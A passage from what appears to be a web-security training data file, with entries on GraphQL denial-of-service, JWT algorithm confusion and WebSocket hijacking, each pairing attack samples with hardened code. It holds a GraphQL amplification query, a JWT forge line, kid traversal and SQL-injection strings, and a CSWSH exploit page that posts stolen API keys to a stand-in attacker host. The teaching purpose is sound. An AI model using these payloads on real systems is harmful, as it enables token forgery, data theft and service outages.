        title: "Token-Bucket Quotas & Denial-of-Wallet Protection",
        explanation:
          "When endpoints invoke paid downstream APIs (SMS, KYC, LLM inference, PDF rendering), rate limits must be expressed in compute/cost units per tenant per day rather than raw HTTP request counts alone.",
        keyMechanism:
          "Enforce per-tenant cost quotas and billing circuit breakers at the API gateway.",
        example:
          "Enforcing `INCRBY cost:tenant_42:2026-12-11 <est_tokens>` against a daily cap stops one leaked `sk-live-...` API key from running up thousands of dollars in metered LLM calls.",
      },
      {
        title: "Strict OpenAPI / JSON Schema Validation (Inbound & API10 Outbound)",
        explanation:
          "Validating both incoming client requests and incoming responses from third-party APIs/webhooks against strict schemas (additionalProperties: false, bounded string lengths, ReDoS-safe regexes, explicit formats) blocks mass assignment, type confusion, and downstream injection.",
        keyMechanism:
          "Validate both client payloads and third-party API responses through strict JSON Schema / OpenAPI / Zod contracts.",
        example:
          "Parsing partner webhook JSON through `PartnerWebhookSchema.strict()` rejects negative `amountCents` and non-allowlisted `redirectUrl` domains.",
      },
    ],
    practicalExample: {
      title: "GraphQL Complexity/Depth Limiting and Third-Party Webhook Schema Validation",
      scenario:
        "A GraphQL gateway allows exponential nested queries and a billing service ingests third-party webhook payloads without schema checks.",
      vulnerableOrAttack: {
        language: "graphql",
        filename: "dos-query.graphql",
        code: `# Attack 1: Exponential circular query + alias amplification (API4)
query ExploitDoS {
  a1: user(id: "1") { friends(first: 100) { friends(first: 100) { friends(first: 100) { id email } } } }
  a2: user(id: "1") { friends(first: 100) { friends(first: 100) { friends(first: 100) { id email } } } }
  # ... repeated 50 times in one HTTP POST
}`,
        annotation:
          "A single HTTP request triggers millions of nested resolver calls, bypassing HTTP-level RPS rate limits.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "graphql-and-api10-hardened.ts",
        code: `import depthLimit from "graphql-depth-limit";
import { createComplexityLimitRule } from "graphql-validation-complexity";
import { z } from "zod";

// 1. GraphQL validation rules executed prior to resolver execution
export const graphqlValidationRules = [
  depthLimit(5),
  createComplexityLimitRule(1000, {
    scalarCost: 1,
    objectCost: 5,
    listFactor: 10,
  }),
];

// 2. API10: Strictly validate third-party API/webhook responses before trusting data
const PartnerWebhookSchema = z
  .object({
    eventId: z.string().uuid(),
    status: z.enum(["paid", "failed"]),
    amountCents: z.number().int().positive().max(10_000_000),
    redirectUrl: z
      .string()
      .url()
      .refine(
        (u) => {
          const parsed = new URL(u);
          return parsed.protocol === "https:" && parsed.hostname === "checkout.partner.example";
        },
        { message: "Untrusted redirect destination" }
      ),
  })
  .strict();

export function parsePartnerWebhook(rawThirdPartyJson: unknown) {
  return PartnerWebhookSchema.parse(rawThirdPartyJson);
}`,
        annotation:
          "Caps GraphQL nesting depth and weighted resolver complexity pre-execution, and enforces strict schema and destination-host contracts on third-party data (API10).",
      },
      walkthrough: [
        "In `dos-query.graphql`, nesting `friends(first: 100)` four levels deep and repeating via aliases explodes database and resolver load under one HTTP request.",
        "Adding `depthLimit(5)` and `createComplexityLimitRule(1000)` computes the static query AST cost before any resolver executes and rejects over-budget queries immediately.",
        "For third-party integrations (API10), `PartnerWebhookSchema` blocks unexpected fields, negative amounts, `javascript:` URIs, and untrusted redirect hosts from entering internal logic.",
        "Pair pre-execution validation rules with disabled HTTP query batching (or per-batch cost budgets) and persisted query allowlists, then confirm deep queries and malformed webhooks fail before touching database resolvers.",
      ],
    },
    caveats: [
      {
        title: "Depth Limits Alone Do Not Stop Alias or Batch DoS",
        detail:
          "A flat query at depth 2 with 500 aliased fields (`a1: expensiveSearch ... a500: expensiveSearch`) passes a depth limit of 5 cleanly; you must also enforce complexity/cost and alias limits.",
        example:
          "A query repeating `a1: search` through `a500: search` has depth `2` and sails past `depthLimit(5)` unless alias and complexity caps are enabled.",
      },
      {
        title: "OpenAPI Schema Regexes Can Introduce ReDoS",
        detail:
          "Validating input with catastrophic-backtracking regex patterns (e.g., `(a+)+$`) turns the schema validator itself into a CPU DoS target; use RE2 or linear-time validators.",
        example:
          "Feeding 40 repeated `a` characters followed by `!` into a backtracking regex `(a+)+$` stalls the Node event loop during input validation.",
      },
      {
        title: "GraphQL HTTP Batching Multiplies Single-Document Limits",
        detail:
          "Endpoints accepting JSON arrays of GraphQL operations (`[{ \"query\": \"...\" }, ...]`) run depth and complexity checks per item; disable query batching in production or enforce an aggregate complexity ceiling across the entire batch.",
        example:
          "Sending an array of 50 operations each scoring `900` stays below a `1000` per-query cap while consuming `45000` total complexity in one HTTP call.",
      },
    ],
    edgeCases: [
      {
        title: "GraphQL Field Duplication & Circular Fragments",
        scenario:
          "An attacker hides massive field duplication inside named GraphQL fragments (`fragment F on User { ... }`) or forces parser CPU exhaustion via deeply nested selection sets before validation runs.",
        mitigation:
          "Enforce maximum raw query byte size, max parser token count, and disable arbitrary dynamic queries in favor of Persisted Queries in production.",
        example:
          "Expanding `fragment A on User { ...B ...B }` ten levels deep yields `1024` AST nodes from a tiny document unless `maxTokens` and persisted query hashes reject dynamic queries early.",
      },
      {
        title: "Unsafe Third-Party Redirect / Content Ingestion (API10)",
        scenario:
          "A backend fetches user avatar metadata from an external OAuth provider or shipping API and inserts the returned string directly into SQL or HTML without validation.",
        mitigation:
          "Treat all third-party API responses identically to untrusted browser input: validate types, lengths, and URL schemes before storage or rendering.",
        example:
          "A compromised partner webhook sending `\"redirectUrl\": \"https://phish.example\"` tricks an unvalidated handler unless the URL host is allowlisted.",
      },
      {
        title: "Deep OFFSET Scans & Argument-Blind Complexity Scoring",
        scenario:
          "An API caps `limit` at 100 yet accepts `?offset=5000000`, forcing full-table scans, or runs static GraphQL complexity scoring that ignores `friends(first: 999999)` list multipliers.",
        mitigation:
          "Use cursor (keyset) pagination instead of high offsets, clamp `first`/`limit` strictly (`1..100`) at validation time, and configure complexity rules to multiply node cost by the parsed list argument.",
        example:
          "Querying `GET /api/orders?limit=50&offset=5000000` still scans 5 million rows unless cursor pagination (`?after=<id>`) replaces `OFFSET`.",
      },
    ],
    detection: [
      {
        source: "API gateway / GraphQL engine logs",
        signal:
          "Spikes in rejected operations hitting depth, alias, complexity, or payload-size ceilings, or production clients probing `__schema`/`__type` introspection and HTTP batch arrays.",
        example:
          "`route=/graphql err=GRAPHQL_COMPLEXITY_LIMIT cost=4820 max=1000 client=key_94` captures blocked GraphQL amplification probes.",
      },
      {
        source: "APM & database slow-query telemetry",
        signal:
          "Sudden p99 latency spikes, connection-pool exhaustion, or queries with large `OFFSET` scans and deep nested joins correlated to a single API key or tenant.",
        example:
          "`db_slow_query duration_ms=8420 sql_pattern=\"OFFSET $1\" offset=4500000 tenant=t_31` highlights pagination resource exhaustion.",
      },
      {
        source: "Webhook ingestion & billing alerts",
        signal:
          "API10 third-party schema validation rejections and per-tenant compute/downstream spend anomalies exceeding daily budget caps.",
        example:
          "`webhook=partner_billing status=400 err=\"Untrusted redirect destination\" daily_spend_pct=140%` flags API10 drift and spend spikes.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Stand up a local Apollo/Yoga GraphQL server in Docker, test depth/alias/batch DoS with InQL or BatchQL, then add depth limits, complexity scoring, and persisted query allowlists.",
      tools: ["Burp InQL", "GraphQL Voyager", "k6", "Zod / AJV"],
      verificationSteps: [
        "Submit a depth-8 circular query and verify the GraphQL validation layer rejects it before calling any database resolver.",
        "Send a flat query with 100 aliases and verify complexity budgeting blocks execution.",
        "Feed malformed third-party JSON (negative numbers, extra keys, `javascript:` or untrusted redirect host) to the API10 schema parser and verify rejection.",
        "Send a batched JSON array of 20 operations and a `friends(first: 10000)` query to the local server, confirming batch limits and argument caps reject both pre-execution.",
      ],
    },
    relatedIds: [5, 25, 26, 117],
  },
  {
    id: 28,
    slug: "28-jwt-exploitation-hardening",
    stageId: 1,
    title: "JWT Exploitation & Hardening (Algorithm Confusion & Lifetimes)",
    type: "Both",
    difficulty: "Intermediate",
    summary:
      "Test and harden JSON Web Tokens (JWTs): catch algorithm confusion and weak signing secrets. Enforce short token lifetimes, strict signature checks, and a fixed list of allowed algorithms.",
    mentalModel:
      "A JWT carries signed, self-asserted claims, so the server verifies a signature instead of looking up the session in a database. The JWT header is attacker-controlled input that code reads before the signature is verified. If the library obeys header fields like `alg`, `kid`, `jku`, or `x5u`, the attacker chooses how the server verifies the token. Algorithm confusion is the classic case: a server that accepts HMAC with the public RSA key as the secret. The fix is to ignore header-driven choices. Pin the allowed algorithm in server code, validate the `iss` and `aud` claims, keep token lifetimes short, and never fetch keys from an untrusted source.",
    instantExamples: {
      small:
        "Calling `jwt.verify(token, PUBLIC_KEY)` without pinning `algorithms: ['RS256']` lets an `HS256` header verify an HMAC computed with the public key bytes.",
      tricky:
        "A validly signed OIDC ID Token (`typ: JWT`) can still be replayed against a resource API if the verifier checks signature and `exp` but skips `aud` and `typ`.",
    },
    standards: [
      "OWASP Top 10:2025 A07 Authentication Failures",
      "OWASP ASVS 5.0 V9 Self-Contained Tokens",
      "RFC 8725 JSON Web Token Best Current Practices",
      "CWE-347 Improper Verification of Cryptographic Signature",
    ],
    subtopics: [
      {
        title: "Algorithm None & RS256-to-HS256 Confusion",
        explanation:
          "Legacy verifiers accepted 'alg: none' with an empty signature, or used a single `verify(token, key)` parameter where switching header `'alg'` from RS256 (asymmetric) to HS256 (symmetric) made the server verify an HMAC signature using its publicly known RSA public key as the HMAC secret.",
        keyMechanism:
          "Pin an explicit single-family allowlist (`algorithms: ['RS256']` or `'EdDSA'`) in verifier options and separate asymmetric/symmetric keys.",
        example:
          "Pinning `algorithms: ['ES256']` in `jose.jwtVerify()` rejects any token advertising `alg: none` or `alg: HS256` before signature math runs.",
      },
      {
        title: "Header Parameter Injection: kid, jku, and x5u",
        explanation:
          "The 'kid' (Key ID) header tells the server which key to fetch. Unsanitized 'kid' values lead to SQL injection (`' UNION SELECT 'known_secret'--`) or path traversal (`../../../../dev/null`, signing with an empty string). Similarly, trusting 'jku' or 'x5u' URLs forces SSRF to fetch an attacker's JWKS.",
        keyMechanism:
          "Restrict 'kid' to an explicit alphanumeric key map / static JWKS endpoint and reject 'jku', 'x5u', and embedded 'jwk' headers.",
        example:
          "Resolving `header.kid` through an in-memory `Map` of preloaded JWKS keys stops path traversal, SQL injection, and external `jku` fetches.",
      },
      {
        title: "Weak HMAC Secrets & Claim Validation Gaps",
        explanation:
          "HS256 tokens signed with dictionary words or default secrets can be cracked offline via hashcat in seconds. Additionally, omitting 'aud' (audience) and 'iss' (issuer) validation allows cross-service token replay (confused deputy across microservices).",
        keyMechanism:
          "Prefer asymmetric EdDSA/ES256 (or 256-bit+ high-entropy HS256 secrets) and enforce strict iss, aud, exp, and nbf checks.",
        example:
          "Validating `issuer: 'https://auth.example.com'` and `audience: 'api.example.com'` blocks tokens issued for a billing service from calling an admin API.",
      },
      {
        title: "Short Lifetimes, Refresh Rotation & Revocation",
        explanation:
          "Stateless JWTs remain valid until 'exp' even after logout or password change unless checked against a revocation store. Keep access token TTLs short (5-15 minutes), rotate refresh tokens with reuse detection, and maintain a Redis JTI denylist for high-risk revocations.",
        keyMechanism:
          "Pair 5-15 minute access JWTs with stateful opaque refresh tokens stored in HttpOnly, Secure, SameSite cookies.",
        example:
          "Adding `maxTokenAge: '15m'` plus a Redis `jti` denylist ensures logged-out sessions stop working immediately instead of staying live for hours.",
      },
    ],
    practicalExample: {
      title: "RS256-to-HS256 Algorithm Confusion vs. Pinned JOSE Verification",
      scenario:
        "An API reads the JWT header dynamically with a permissive library call, letting an attacker sign forged admin tokens using the public key under HS256.",
      vulnerableOrAttack: {
        language: "javascript",
        filename: "jwt-vulnerable.js",
        code: `import jwt from "jsonwebtoken";
import fs from "node:fs";

const PUBLIC_KEY = fs.readFileSync("./keys/public.pem", "utf8");

export function verifyVulnerable(token) {
  // Vulnerable: missing 'algorithms' option in older versions / permissive wrappers
  // allows attacker to set header {"alg":"HS256"} and sign HMAC using PUBLIC_KEY bytes
  return jwt.verify(token, PUBLIC_KEY);
}

// Attacker forge script:
// const forged = jwt.sign({ sub: "1", role: "admin" }, PUBLIC_KEY, { algorithm: "HS256" });`,
        annotation:
          "Failing to pin the expected asymmetric algorithm lets an attacker convert an RS256 verifier into an HS256 verifier keyed with the public PEM.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "jwt-hardened.ts",
        code: `import { jwtVerify, importSPKI } from "jose";
import fs from "node:fs";

const PUBLIC_PEM = fs.readFileSync("./keys/public.pem", "utf8");
const PUBLIC_KEY_PROMISE = importSPKI(PUBLIC_PEM, "ES256");

export async function verifyHardened(token: string) {
  const key = await PUBLIC_KEY_PROMISE;
  const { payload } = await jwtVerify(token, key, {
    algorithms: ["ES256"], // Strict explicit algorithm pinning
    issuer: "https://auth.example.com",
    audience: "api.example.com",
    maxTokenAge: "15m",
    clockTolerance: 5,
    requiredClaims: ["sub", "exp", "iat", "jti"],
  });

  if (await isRevokedJti(String(payload.jti))) {
    throw new Error("Token revoked");
  }
  return payload;
}`,
        annotation:
          "Uses modern jose with importSPKI, pins ES256 exclusively, bounds token age to 15 minutes, validates issuer/audience/requiredClaims, and checks JTI revocation.",
      },
      walkthrough: [
        "In `jwt-vulnerable.js`, an attacker fetches the public key from `/.well-known/jwks.json`, sets `alg: HS256`, and computes an HMAC-SHA256 using the public PEM bytes (mitigated in newer `jsonwebtoken` v9 unless asymmetric checks are overridden).",
        "In `jwt-hardened.ts`, `importSPKI` binds the key explicitly to `ES256` and `jwtVerify` rejects any token whose header `alg` is not `ES256`.",
        "Strict `issuer`, `audience`, `maxTokenAge: '15m'`, short `clockTolerance`, `requiredClaims`, and `jti` revocation checks close cross-service replay, overly long token lifetimes, and post-logout reuse.",
        "Verify by submitting tokens with `alg: none`, `alg: HS256`, wrong `aud`, age >15 minutes, and revoked `jti` values against a local verifier and confirming every case throws before reaching route handlers.",
      ],
    },
    caveats: [
      {
        title: "Storing JWTs in localStorage Exposes Them to XSS",
        detail:
          "Any XSS flaw immediately exfiltrates tokens stored in localStorage or sessionStorage; prefer HttpOnly, Secure, SameSite cookies or BFF (Backend-for-Frontend) session proxies.",
        example:
          "Reading `localStorage.getItem('access_token')` is possible from any script on the origin, whereas an `HttpOnly` cookie is unreadable from `document.cookie`.",
      },
      {
        title: "Unencrypted JWT Claims Are Publicly Readable",
        detail:
          "Standard JWS tokens are only Base64URL-encoded, not encrypted; never put PII, internal secrets, or database passwords inside JWT claims.",
        example:
          "Decoding the middle segment of a JWS with `atob()` immediately reveals every claim in plaintext to browsers, proxies, and log collectors.",
      },
      {
        title: "Key Rotation Overlap Window Must Respect Max TTL",
        detail:
          "Dropping an old public key from JWKS immediately upon rotation invalidates active sessions; retain retiring verification keys for at least one maximum access-token lifetime.",
        example:
          "Removing `kid: key-2026-01` immediately after switching signers to `key-2026-02` breaks every valid 15-minute access token issued minutes earlier.",
      },
    ],
    edgeCases: [
      {
        title: "JWT kid SQL Injection and Path Traversal",
        scenario:
          "A verifier resolves `kid` by reading `/app/keys/${header.kid}` or querying `SELECT key FROM signing_keys WHERE id = '${header.kid}'`. Sending `kid: '../../../../dev/null'` (empty secret) or SQL `UNION SELECT '123'` lets the attacker pick the signing secret.",
        mitigation:
          "Never use `kid` in SQL concatenation or file paths; look up `kid` strictly in an in-memory `Map` of preloaded JWKS keys matching `^[a-zA-Z0-9_-]{1,64}$`.",
        example:
          "A verifier validating `kid` against `^[a-zA-Z0-9_-]{1,64}$` rejects path-traversal or quote characters before any key lookup occurs.",
      },
      {
        title: "Embedded JWK & JKU SSRF Spoofing",
        scenario:
          "An endpoint trusts the self-signed `jwk` embedded inside the JWT header or fetches `jku: https://attacker.example/jwks.json` directly.",
        mitigation:
          "Ignore embedded `jwk`, `jku`, and `x5u` headers entirely; load verification keys exclusively from a statically configured trusted JWKS URL or local key store.",
        example:
          "Supplying an untrusted `jku: https://untrusted.example/jwks.json` header fails closed when keys are loaded only from a pinned server URL.",
      },
      {
        title: "Cross-Service Token Substitution & Missing `typ` Validation",
        scenario:
          "An identity provider signs OIDC ID Tokens (`typ: JWT`) and OAuth Access Tokens (`typ: at+jwt`) with the same JWKS key; an API that omits `aud` or `typ` checks accepts an ID Token or a token issued for another service.",
        mitigation:
          "Enforce exact `aud`, `iss`, and `typ` header validation per RFC 8725 and RFC 9068, or segregate signing keys by token purpose.",
        example:
          "Requiring `typ === 'at+jwt'` and `aud === 'api.example.com'` rejects a valid OIDC ID token presented to a backend API route.",
      },
    ],
    detection: [
      {
        source: "API gateway / auth middleware logs",
        signal:
          "Spikes in JWT verification errors categorized by reason (`alg` mismatch, invalid `iss`/`aud`, unknown `kid`, `maxTokenAge`/`exp` exceeded, or revoked `jti` replay) per IP or subject.",
        example:
          "`auth=jwt_reject reason=ERR_JWS_ALG_NOT_ALLOWED hdr_alg=HS256 expected=ES256 src=198.51.100.5` flags algorithm-confusion probing.",
      },
      {
        source: "WAF / request inspection telemetry",
        signal:
          "Decoded bearer headers containing `alg: none`, untrusted `jku`/`x5u`/`jwk` fields, or path-traversal and SQL characters inside `kid`.",
        example:
          "`rule=JWT_Header_Anomaly hdr_field=jku value=\"https://probe.example/jwks.json\" status=401` alerts on untrusted key-header injection.",
      },
      {
        source: "IdP & JWKS audit logs",
        signal:
          "Tokens minted with `exp - iat` exceeding policy (>15 minutes for access tokens), unexpected JWKS key additions, or refresh-token reuse triggering session-family revocation.",
        example:
          "`idp_event=refresh_reuse_detected family_id=fam_902 action=revoke_all_sessions userId=u_331` catches stolen refresh-token replay.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger JWT Attacks labs (alg=none, weak secret brute-force, kid path traversal, jwk/jku injection, and RS256-to-HS256 confusion), then test a local `jose` verifier.",
      tools: ["Burp JWT Editor", "jwt_tool", "hashcat", "jose"],
      verificationSteps: [
        "Use `jwt_tool` or JWT Editor to test `alg=none`, HS256 public-key confusion, and `kid` traversal (`../../../dev/null`) against a local test endpoint.",
        "Run `hashcat -m 16500` against a weak HS256 sample token in your lab to observe dictionary-secret cracking speed.",
        "Confirm the hardened `jose` verifier rejects all manipulated headers and honors `jti` revocation.",
        "Replay an expired JWT, a token older than 15 minutes (`iat`), and a valid token minted for a different `aud`, verifying HTTP 401 on each.",
      ],
    },
    relatedIds: [24, 64, 65, 92, 94],
  },
  {
    id: 29,
    slug: "29-websocket-security-cswsh-testing",
    stageId: 1,
    title: "WebSocket Security & CSWSH Testing",
    type: "Both",
    difficulty: "Intermediate",
    summary:
      "Find Cross-Site WebSocket Hijacking (CSWSH) and missed per-message authorization on live WebSocket channels. Enforce origin checks at the handshake and an auth check on every message.",
    mentalModel:
      "A WebSocket starts as one HTTP Upgrade request and then becomes a long-lived two-way TCP channel. The browser sends the ambient session cookies with that handshake no matter which site calls `new WebSocket('wss://...')`, and it does not apply CORS preflight checks here like it does for normal cross-site requests. A server that trusts cookies but does not verify the Origin header is open to CSWSH: a victim's browser opens the socket while the attacker's page drives it. Also, HTTP middleware runs once at the handshake. Every later message must re-check authorization and clean its input on its own.",
    instantExamples: {
      small:
        "Opening `new WebSocket('wss://app.example/ws')` from a third-party origin attaches ambient cookies without CORS preflight unless the server validates `Origin` and a one-time ticket.",
      tricky:
        "Checking `origin.includes('app.example.com')` accepts `https://app.example.com.other.test`, and an already-open socket keeps working after logout unless each message re-checks session status.",
    },
    standards: [
      "OWASP Top 10:2025 A01 Broken Access Control",
      "OWASP ASVS 5.0 V4.4 WebSockets",
      "RFC 6455 The WebSocket Protocol",
      "CWE-352 Cross-Site Request Forgery",
    ],
    subtopics: [
      {
        title: "Cross-Site WebSocket Hijacking (CSWSH)",
        explanation:
          "When a malicious third-party page executes `const ws = new WebSocket('wss://victim.example/chat')`, the browser sends the victim's session cookies automatically. Without server-side Origin checks or handshake CSRF tokens, the attacker reads private messages and dispatches authenticated commands.",
        keyMechanism:
          "Validate the Origin header strictly against an exact-match origin allowlist on every WebSocket upgrade request and bind a short-lived CSRF/ticket token.",
        example:
          "Rejecting any `Upgrade: websocket` handshake where `!ALLOWED_ORIGINS.has(req.headers.origin)` returns HTTP 403 before protocol switching.",
      },
      {
        title: "Per-Message Authentication, Expiry & BOLA",
        explanation:
          "WebSocket connections stay open for hours, outliving revoked JWTs or downgraded user permissions. Servers must verify per-frame authorization (e.g., whether user A is still permitted to subscribe to room B) and terminate sockets upon token expiration or logout.",
        keyMechanism:
          "Check object-level authorization and session validity on every inbound message rather than trusting handshake state forever.",
        example:
          "Calling `isSessionActive(session.id)` inside `ws.on('message')` closes the socket with code `4401` on the very next frame after logout.",
      },
      {
        title: "WebSocket Input Injection (XSS, SQLi & Prototype Pollution)",
        explanation:
          "Automated HTTP scanners often test only the Upgrade request and ignore binary/JSON WebSocket frames. Attackers inject SQLi, stored XSS, or prototype pollution payloads inside messages (e.g., `{\"action\":\"search\",\"q\":\"' OR 1=1--\"}`).",
        keyMechanism:
          "Parse and validate every WebSocket message against strict schemas and apply parameterized queries / output encoding downstream.",
        example:
          "Validating every JSON frame through a strict Zod schema and closing with `1008` on mismatch blocks unvalidated fields from reaching SQL or DOM sinks.",
      },
      {
        title: "wss:// Transport, Frame Size & Rate Limits",
        explanation:
          "Plaintext `ws://` traffic exposes tokens and messages to MITM tampering, while unbounded `maxPayload` settings allow memory-exhaustion DoS via huge frames or frame floods.",
        keyMechanism:
          "Mandate `wss://` (TLS), set `maxPayload` bounds (e.g., 64 KB), and enforce per-connection message rate limits.",
        example:
          "Configuring `new WebSocketServer({ maxPayload: 64 * 1024 })` immediately terminates oversized frames with RFC 6455 close code `1009`.",
      },
    ],
    practicalExample: {
      title: "CSWSH Exploit Page vs. Strict Origin + Ticket-Auth WebSocket Upgrade",
      scenario:
        "A trading dashboard opens a WebSocket using cookie authentication without verifying Origin, allowing any malicious site visited by the user to stream orders and execute trades.",
      vulnerableOrAttack: {
        language: "html",
        filename: "cswsh-exploit.html",
        code: `<!DOCTYPE html>
<html>
<body>
<script>
  // Runs on https://attacker.example when an authenticated victim visits
  // Browser automatically attaches victim's session cookies to wss://app.example/ws
  const ws = new WebSocket("wss://app.example/ws");
  ws.onopen = () => {
    ws.send(JSON.stringify({ action: "export_api_keys" }));
  };
  ws.onmessage = (event) => {
    fetch("https://attacker.example/collect", {
      method: "POST",
      body: event.data,
      mode: "no-cors"
    });
  };
</script>
</body>
</html>`,
        annotation:
          "Demonstrates CSWSH: SameSite=None or Lax-bypassed cookie auth combined with missing Origin validation exposes full bidirectional control to third-party pages.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "ws-hardened.ts",
        code: `import { WebSocketServer } from "ws";
import type { IncomingMessage } from "node:http";

const ALLOWED_ORIGINS = new Set(["https://app.example.com"]);
const wss = new WebSocketServer({ noServer: true, maxPayload: 64 * 1024 });

export async function handleUpgrade(req: IncomingMessage, socket: any, head: Buffer) {
  const origin = req.headers.origin;
  // 1. Exact Origin allowlist check (rejects missing, null, and substring spoofs)
  if (!origin || !ALLOWED_ORIGINS.has(origin)) {
    socket.write("HTTP/1.1 403 Forbidden\\r\\n\\r\\n");
    socket.destroy();
    return;
  }

  // 2. Verify single-use opaque ticket issued via authenticated CSRF-protected POST
  const url = new URL(req.url ?? "/", "https://app.example.com");
  const ticket = url.searchParams.get("ticket");
  const session = ticket ? await consumeOneTimeWsTicket(ticket) : null;
  if (!session) {
    socket.write("HTTP/1.1 401 Unauthorized\\r\\n\\r\\n");
    socket.destroy();
    return;
  }

  wss.handleUpgrade(req, socket, head, (ws) => {
    ws.on("message", async (raw) => {
      try {
        // 3. Re-check session status and per-message schema/BOLA inside frame handler
        if (!(await isSessionActive(session.id))) return ws.close(4401, "Session expired");
        await dispatchValidatedMessage(session, raw.toString("utf8"));
      } catch {
        ws.close(1008, "Policy violation");
      }
    });
  });
}`,
        annotation:
          "Rejects invalid/null Origins before upgrading, requires a one-time CSRF-protected handshake ticket, caps maxPayload, re-validates session state per message, and fails closed with RFC 6455 code 1008 on errors.",
      },
      walkthrough: [
        "In `cswsh-exploit.html`, a third-party site opens `wss://app.example/ws`; the browser attaches cookies automatically without sending a CORS preflight.",
        "In `ws-hardened.ts`, `handleUpgrade` verifies `req.headers.origin` against an exact `Set` before switching protocols.",
        "The client must first acquire a single-use short-lived WebSocket ticket via an authenticated CSRF-protected `POST`, decoupling socket auth from ambient cookies.",
        "Inside the `message` listener, every frame re-checks `isSessionActive`, enforces schema and object authorization, and wraps async execution in `try/catch` to close invalid sessions fail-closed with RFC 6455 code `1008`.",
      ],
    },
    caveats: [
      {
        title: "SameSite=Lax Protects Most Cookies, Except Top-Level / Legacy Cases",
        detail:
          "Modern browsers treat SameSite=Lax cookies as withheld on cross-site WebSocket upgrades, yet cross-subdomain attacks, SameSite=None cookies, and older clients remain exposed without Origin + ticket validation.",
        example:
          "A compromised sibling subdomain sharing a parent cookie still passes `SameSite=Lax` during upgrade unless exact-match `Origin` and one-time tickets are enforced.",
      },
      {
        title: "Passing Long-Lived JWTs in ?token= Query Strings",
        detail:
          "Query string tokens leak into proxy access logs, browser history, and APM traces; use short-lived single-use opaque tickets (5-second TTL) instead of long-lived JWTs.",
        example:
          "Putting `?token=eyJ...` in `wss://app.example/ws?token=...` records the bearer credential in reverse-proxy access logs, whereas a 5-second single-use ticket expires immediately.",
      },
      {
        title: "Sec-WebSocket-Protocol Token Smuggling & Zombie Connections",
        detail:
          "Stuffing bearer tokens into `Sec-WebSocket-Protocol` leaks credentials into reverse-proxy logs and breaks subprotocol negotiation; use single-use tickets and enforce server-side ping/pong idle timeouts so revoked sockets do not linger.",
        example:
          "Sending `Sec-WebSocket-Protocol: bearer, <jwt>` causes proxies to log the header and requires echoing an unsupported subprotocol unless one-time tickets are used.",
      },
    ],
    edgeCases: [
      {
        title: "CSWSH Origin Regex Bypass & Null Origin",
        scenario:
          "A server checks `origin.includes('app.example.com')` or `/^https:\\/\\/.*app\\.example\\.com/` and allows `null` for local dev. Attackers bypass this via `https://app.example.com.attacker.example` or an `<iframe sandbox>` emitting `Origin: null`.",
        mitigation:
          "Use exact Set equality (`ALLOWED_ORIGINS.has(origin)`) rather than substring or unanchored regex checks, and never allow `null` in production.",
        example:
          "An `<iframe sandbox>` emits `Origin: null`, which passes naive dev allowlists unless `ALLOWED_ORIGINS` contains only exact production `https://` origins.",
      },
      {
        title: "Cross-Message State Confusion & Channel Subscription BOLA",
        scenario:
          "A socket authenticates as User A, then sends `{\"type\":\"subscribe\",\"channel\":\"org-999-alerts\"}` without verifying User A belongs to org-999.",
        mitigation:
          "Enforce tenant/resource authorization on every subscribe, publish, and action frame.",
        example:
          "Sending `{\"type\":\"subscribe\",\"channel\":\"org-999-alerts\"}` on a valid `org-100` socket succeeds unless the subscribe handler verifies tenant membership.",
      },
      {
        title: "Sibling-Subdomain Cookie Scoping & Stripped Origin Headers",
        scenario:
          "Session cookies use `Domain=.example.com`, allowing a compromised sibling subdomain (`docs.example.com`) to open authenticated WebSockets when the allowlist trusts `*.example.com` or when a misconfigured proxy strips `Origin`.",
        mitigation:
          "Issue host-only session cookies (omit `Domain`), require exact-match Origin entries, and reject upgrades missing an `Origin` header on browser-facing endpoints.",
        example:
          "Omitting the `Domain` attribute keeps session cookies scoped strictly to `app.example.com`, preventing `docs.example.com` from attaching them on upgrade.",
      },
    ],
    detection: [
      {
        source: "Reverse proxy / WebSocket gateway logs",
        signal:
          "HTTP 403 rejections on `Upgrade: websocket` handshakes caused by unexpected, missing, or `null` `Origin` headers, or repeated HTTP 401 failures from replayed handshake tickets.",
        example:
          "`upgrade=websocket status=403 origin=\"null\" path=/ws src=203.0.113.88` flags a blocked cross-site or sandboxed-iframe handshake.",
      },
      {
        source: "Application WebSocket telemetry",
        signal:
          "Spikes in RFC 6455 close codes `1008` (Policy Violation), `1009` (Message Too Big), or `4401`/`4403` disconnects per user indicating frame fuzzing, oversized payloads, or channel BOLA attempts.",
        example:
          "`ws_close code=1008 reason=\"Policy violation\" userId=u_604 count_5m=14` highlights repeated invalid or unauthorized WebSocket frames.",
      },
      {
        source: "Connection & session lifecycle metrics",
        signal:
          "Open WebSocket sessions emitting frames after session logout/revocation or exceeding per-connection frame-rate ceilings.",
        example:
          "`ws_event=frame_after_revocation session_id=s_912 close_code=4401` confirms active enforcement against zombie connections.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger WebSockets labs (XSS via WebSocket, Origin/IP-spoof filter bypass, and Cross-Site WebSocket Hijacking), then verify origin and per-frame checks against a local Node `ws` server.",
      tools: ["Burp Suite WebSockets History", "websocat", "wscat", "HTML PoC"],
      verificationSteps: [
        "Intercept a WebSocket handshake in Burp and replay it with `Origin: https://evil.example` and `Origin: null`; verify HTTP 403 rejection.",
        "Verify a single-use handshake ticket fails with HTTP 401 if replayed on a second upgrade request.",
        "Send malformed JSON and unauthorized channel subscription frames through Burp WebSocket Repeater and confirm per-message rejection with close code `1008`.",
        "Revoke the lab user's session while a `localhost` WebSocket stays open, transmit another frame, and confirm immediate closure with code `4401`.",
      ],
    },
    relatedIds: [6, 9, 10, 12, 24],
  },
  {
    id: 30,
    slug: "30-web-proxy-interception-automated-fuzzing",
    stageId: 1,
    title: "Web Proxy Interception & Automated Web Fuzzing",
    type: "Offensive",
    difficulty: "Foundation",
    summary:
      "Use intercepting proxies (Burp Suite, OWASP ZAP) and fuzzers (ffuf, Nuclei) to read raw HTTP traffic, find hidden endpoints and parameters, and test access control bypasses with tools such as Autorize.",
    mentalModel:
